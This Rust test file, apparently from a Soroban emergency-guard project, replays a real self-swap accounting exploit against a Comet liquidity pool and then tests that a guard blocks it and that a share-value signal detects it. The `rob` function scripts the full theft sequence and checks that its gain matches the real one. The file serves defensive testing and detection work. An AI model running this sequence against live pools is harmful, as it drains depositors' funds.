//! The theft of 25 August 2026, on the very code that was robbed.
//!
//! A swap of a token for itself makes the pool's books forget the money that
//! came in. The thief then buys shares for less than they are worth, has the
//! books corrected with `gulp`, and leaves with more than they brought.

use cliquet::{Period, Rule};
use cliquet_tests::*;
use soroban_sdk::{
    testutils::{Address as _, Ledger as _},
    token::{StellarAssetClient, TokenClient},
    vec, Address, Env, IntoVal, TryFromVal, Val, Vec,
};

/// What the pool held when the theft began. The dollars are three times the
/// first swap of transaction 41c898a1, to the unit. The rest follows from what
/// the thief got back.
const BLND: i128 = 738_813_777_000_000;
const USDC: i128 = 7_782_309_517_248;
const SWAPS: [(&str, u32); 2] = [("swap_exact_amount_in", 0), ("swap_exact_amount_out", 0)];
const THE_OTHER_TOKEN: Rule = Rule::Distinct(2);

struct Pool {
    env: Env,
    fleet: Fleet,
    id: Address,
    blnd: Address,
    usdc: Address,
    saver: Address,
    thief: Address,
}

impl Pool {
    fn new() -> Pool {
        let env = bench_env();
        env.cost_estimate().disable_resource_limits();
        let token = || env.register_stellar_asset_contract_v2(Address::generate(&env)).address();
        let (blnd, usdc) = (token(), token());
        let fleet = Fleet::open(&env, &real("comet"), "exit_pool");
        let id = fleet.deploy(vec![&env]);
        let (saver, thief) = (Address::generate(&env), Address::generate(&env));
        let pool = Pool { env, fleet, id, blnd, usdc, saver, thief };
        pool.mint(&pool.blnd, &pool.saver, BLND);
        pool.mint(&pool.usdc, &pool.saver, USDC);
        pool.mint(&pool.usdc, &pool.thief, 530_000 * UNIT);
        let env = &pool.env;
        let tokens = vec![env, pool.blnd.clone(), pool.usdc.clone()];
        let weights = vec![env, 8_000_000i128, 2_000_000];
        let balances = vec![env, BLND, USDC];
        pool.call(
            "init",
            vec![
                env,
                pool.saver.to_val(),
                tokens.to_val(),
                weights.to_val(),
                balances.to_val(),
                30_000i128.into_val(env),
            ],
        )
        .unwrap();
        pool
    }

    fn call(&self, function: &str, args: Vec<Val>) -> Result<Val, Refusal> {
        self.env.cost_estimate().budget().reset_unlimited();
        call(&self.env, &self.id, function, args)
    }

    fn number(&self, function: &str, args: Vec<Val>) -> i128 {
        i128::try_from_val(&self.env, &self.call(function, args).unwrap()).unwrap()
    }

    fn mint(&self, token: &Address, to: &Address, amount: i128) {
        StellarAssetClient::new(&self.env, token).mint(to, &amount);
    }

    fn held(&self, token: &Address, by: &Address) -> i128 {
        TokenClient::new(&self.env, token).balance(by)
    }

    /// What the pool believes it holds.
    fn books(&self) -> i128 {
        self.number("get_balance", vec![&self.env, self.usdc.to_val()])
    }

    fn swap(&self, who: &Address, from: &Address, n: i128, to: &Address) -> Result<Val, Refusal> {
        let e = &self.env;
        let (least, dearest) = (0i128.into_val(e), i128::MAX.into_val(e));
        let args = vec![e, from.to_val(), n.into_val(e), to.to_val(), least, dearest, who.to_val()];
        self.call("swap_exact_amount_in", args)
    }

    fn self_swap(&self) -> Result<Val, Refusal> {
        self.swap(&self.thief, &self.usdc, self.books() / 3, &self.usdc)
    }

    fn deposit(&self, who: &Address, amount: i128) -> Result<Val, Refusal> {
        let e = &self.env;
        let args = vec![e, self.usdc.to_val(), amount.into_val(e), 0i128.into_val(e), who.to_val()];
        self.call("dep_tokn_amt_in_get_lp_tokns_out", args)
    }

    fn leave(&self, who: &Address, shares: i128) -> Result<Val, Refusal> {
        let e = &self.env;
        let least = vec![e, 0i128, 0i128].to_val();
        self.call("exit_pool", vec![e, shares.into_val(e), least, who.to_val()])
    }

    fn gulp(&self) {
        self.call("gulp", vec![&self.env, self.usdc.to_val()]).unwrap();
    }

    /// One of the 36 transactions, step by step. Returns the dollars gained.
    fn rob(&self) -> i128 {
        let before = self.held(&self.usdc, &self.thief);
        self.self_swap().unwrap();
        self.deposit(&self.thief, self.books() / 3).unwrap();
        self.deposit(&self.thief, self.books() / 3).unwrap();
        self.gulp();
        self.leave(&self.thief, self.held(&self.id, &self.thief)).unwrap();
        self.swap(&self.thief, &self.blnd, self.held(&self.blnd, &self.thief), &self.usdc).unwrap();
        self.held(&self.usdc, &self.thief) - before
    }

    /// What one share is worth, from what the pool really holds. The unit does
    /// not matter: only whether it goes down.
    fn share(&self) -> f64 {
        let held = |token| self.held(token, &self.id) as f64;
        let shares = self.number("get_total_supply", vec![&self.env]) as f64;
        held(&self.blnd).powf(0.8) * held(&self.usdc).powf(0.2) / shares
    }
}

#[test]
#[ignore = "run `npm run fetch-real` first"]
fn the_theft_gives_the_same_amount_as_the_real_one() {
    let pool = Pool::new();
    let gained = pool.rob();
    println!("one round takes {} USDC, the first real one took 46372.2449406", gained as f64 / 1e7);
    let real = 463_722_449_406;
    assert!((gained - real).abs() < UNIT / 100, "within a cent");
    // The thief leaves the books in order, so comparing them shows nothing.
    assert_eq!(pool.books(), pool.held(&pool.usdc, &pool.id));
    assert_eq!(pool.held(&pool.blnd, &pool.thief), 0);
}

#[test]
#[ignore = "run `npm run fetch-real` first"]
fn an_emergency_stops_it_midway_and_nothing_else() {
    let pool = Pool::new();
    let env = &pool.env;
    pool.rob();
    pool.self_swap().unwrap();
    pool.fleet.emergency(&pool.id, &SWAPS, THE_OTHER_TOKEN).unwrap();
    assert_only_guards_added(
        &real("comet"),
        &read_code(env, &pool.id),
        &SWAPS.map(|(name, _)| name),
    );

    assert_eq!(pool.self_swap().unwrap_err(), Refusal::Contract(ERR_SAME));
    let (usdc, max) = (pool.usdc.to_val(), i128::MAX.into_val(env));
    let args = vec![env, usdc, max, usdc, UNIT.into_val(env), max, pool.thief.to_val()];
    let other_door = pool.call("swap_exact_amount_out", args);
    assert_eq!(other_door.unwrap_err(), Refusal::Contract(ERR_SAME));

    // Everyone else carries on: both directions, joining and leaving.
    let user = Address::generate(env);
    pool.mint(&pool.usdc, &user, 1_000 * UNIT);
    pool.swap(&user, &pool.usdc, 1_000 * UNIT, &pool.blnd).unwrap();
    pool.swap(&user, &pool.blnd, pool.held(&pool.blnd, &user), &pool.usdc).unwrap();
    pool.deposit(&user, 500 * UNIT).unwrap();
    pool.leave(&user, pool.held(&pool.id, &user)).unwrap();
    pool.leave(&pool.saver, pool.held(&pool.id, &pool.saver) / 2).unwrap();
}

/// Random calls on a guarded pool and on its twin.
#[test]
#[ignore = "run `npm run fetch-real` first"]
fn guarded_and_original_pools_agree() {
    let (mut same, mut refused, mut both_refused) = (0, 0, 0);
    for seed in 1..=6 {
        let mut dice = Dice(0x9E37_79B9_7F4A_7C15u64.wrapping_mul(seed));
        let pools = [Pool::new(), Pool::new()];
        pools[1].fleet.emergency(&pools[1].id, &SWAPS, THE_OTHER_TOKEN).unwrap();
        for pool in &pools {
            pool.mint(&pool.usdc, &pool.saver, 1_000_000 * UNIT);
            pool.mint(&pool.blnd, &pool.saver, 90_000_000 * UNIT);
        }
        for _ in 0..120 {
            let (kind, size) = (dice.roll(6), 20 + dice.roll(24));
            let amount = dice.roll(1 << size) as i128;
            let (from, to) = (dice.roll(2), dice.roll(2));
            let play = |pool: &Pool| {
                let token = |n| if n == 0 { &pool.blnd } else { &pool.usdc };
                match kind {
                    0 => pool.deposit(&pool.saver, amount),
                    1 => pool.leave(&pool.saver, amount * 100),
                    2 => {
                        let (e, max) = (&pool.env, i128::MAX.into_val(&pool.env));
                        let (from, to) = (token(from).to_val(), token(to).to_val());
                        let args =
                            vec![e, from, max, to, amount.into_val(e), max, pool.saver.to_val()];
                        pool.call("swap_exact_amount_out", args)
                    }
                    _ => pool.swap(&pool.saver, token(from), amount, token(to)),
                }
                .map(|value| {
                    // Most answers are a number, or two of them.
                    let bytes = soroban_sdk::xdr::ToXdr::to_xdr(value, &pool.env);
                    bytes.iter().collect::<std::vec::Vec<u8>>()
                })
            };
            let guarded = play(&pools[1]);
            if kind >= 2 && from == to {
                assert_eq!(guarded, Err(Refusal::Contract(ERR_SAME)));
                refused += 1;
                continue;
            }
            match (guarded, play(&pools[0])) {
                (Ok(a), Ok(b)) => {
                    assert_eq!(a, b);
                    same += 1
                }
                (Err(Refusal::Host(_)), Err(Refusal::Host(_))) => both_refused += 1,
                (a, b) => {
                    assert_eq!(a, b);
                    both_refused += 1
                }
            }
        }
        assert_eq!(pools[0].books(), pools[1].books());
    }
    println!("{same} same result, {refused} refused by the guard, {both_refused} refused by both");
    assert!(same > 200 && refused > 100);
}

/// The signal of the bot: honest traffic never lowers what a share is worth,
/// and each round of the theft does.
#[test]
#[ignore = "run `npm run fetch-real` first"]
fn only_a_theft_lowers_what_a_share_is_worth() {
    let pool = Pool::new();
    let (env, saver) = (&pool.env, &pool.saver);
    pool.mint(&pool.usdc, saver, 10_000_000 * UNIT);
    pool.mint(&pool.blnd, saver, 900_000_000 * UNIT);
    let mut dice = Dice(0x9E37_79B9_7F4A_7C15);
    let (mut honest, mut worst) = (0, 0f64);
    let mut peak = pool.share();
    for _ in 0..2_000 {
        let of = |amount: i128, part: u64| amount / 1_000_000 * part as i128;
        let part = 1 + dice.roll(300_000);
        let (blnd, usdc) = (pool.held(&pool.blnd, &pool.id), pool.held(&pool.usdc, &pool.id));
        let shares = pool.held(&pool.id, saver);
        let result = match dice.roll(6) {
            0 => pool.swap(saver, &pool.usdc, of(usdc, part), &pool.blnd),
            1 => pool.swap(saver, &pool.blnd, of(blnd, part), &pool.usdc),
            2 => pool.deposit(saver, of(usdc, part)),
            3 => pool.leave(saver, of(shares, part)),
            4 => {
                let most = vec![env, i64::MAX as i128, i64::MAX as i128].to_val();
                let wanted = of(shares, part).into_val(env);
                pool.call("join_pool", vec![env, wanted, most, saver.to_val()])
            }
            _ => {
                TokenClient::new(env, &pool.usdc).transfer(saver, &pool.id, &(part as i128));
                pool.gulp();
                continue;
            }
        };
        honest += result.is_ok() as u32;
        let now = pool.share();
        worst = worst.min(now / peak - 1.0);
        peak = peak.max(now);
    }
    println!("{honest} honest calls, the worst changes a share by {:.1e} %", worst * 100.0);
    assert!(honest > 1_000 && worst > -1e-9);

    let pool = Pool::new();
    let before = pool.share();
    pool.rob();
    let fall = 100.0 * (1.0 - pool.share() / before);
    println!("one round of the theft lowers it by {fall:.2} %");
    assert!((fall - 1.22).abs() < 0.01);
}

/// Comet does not read the time, but it reads the number of the ledger.
#[test]
#[ignore = "run `npm run fetch-real` first"]
fn a_cap_can_count_ledgers() {
    let pool = Pool::new();
    let day = 17_280;
    let door = [("swap_exact_amount_in", 1)];
    let per = |period| Rule::CapPer(1_000 * UNIT, period);
    let no_clock = pool.fleet.emergency(&pool.id, &door, per(Period::Seconds(day)));
    assert_eq!(no_clock.unwrap_err(), cliquet::Error::NoClock);
    pool.fleet.emergency(&pool.id, &door, per(Period::Ledgers(day))).unwrap();
    let swap = |dollars| pool.swap(&pool.thief, &pool.usdc, dollars * UNIT, &pool.blnd);
    let wait = |ledgers| {
        let now = pool.env.ledger().sequence();
        pool.env.ledger().set_sequence_number(now + ledgers);
    };
    swap(900).unwrap();
    assert_eq!(swap(200).unwrap_err(), Refusal::Contract(ERR_CAP_REACHED));
    wait(day / 10);
    swap(200).unwrap();
    assert_eq!(swap(1).unwrap_err(), Refusal::Contract(ERR_CAP_REACHED));
    wait(day);
    swap(1_000).unwrap();
}
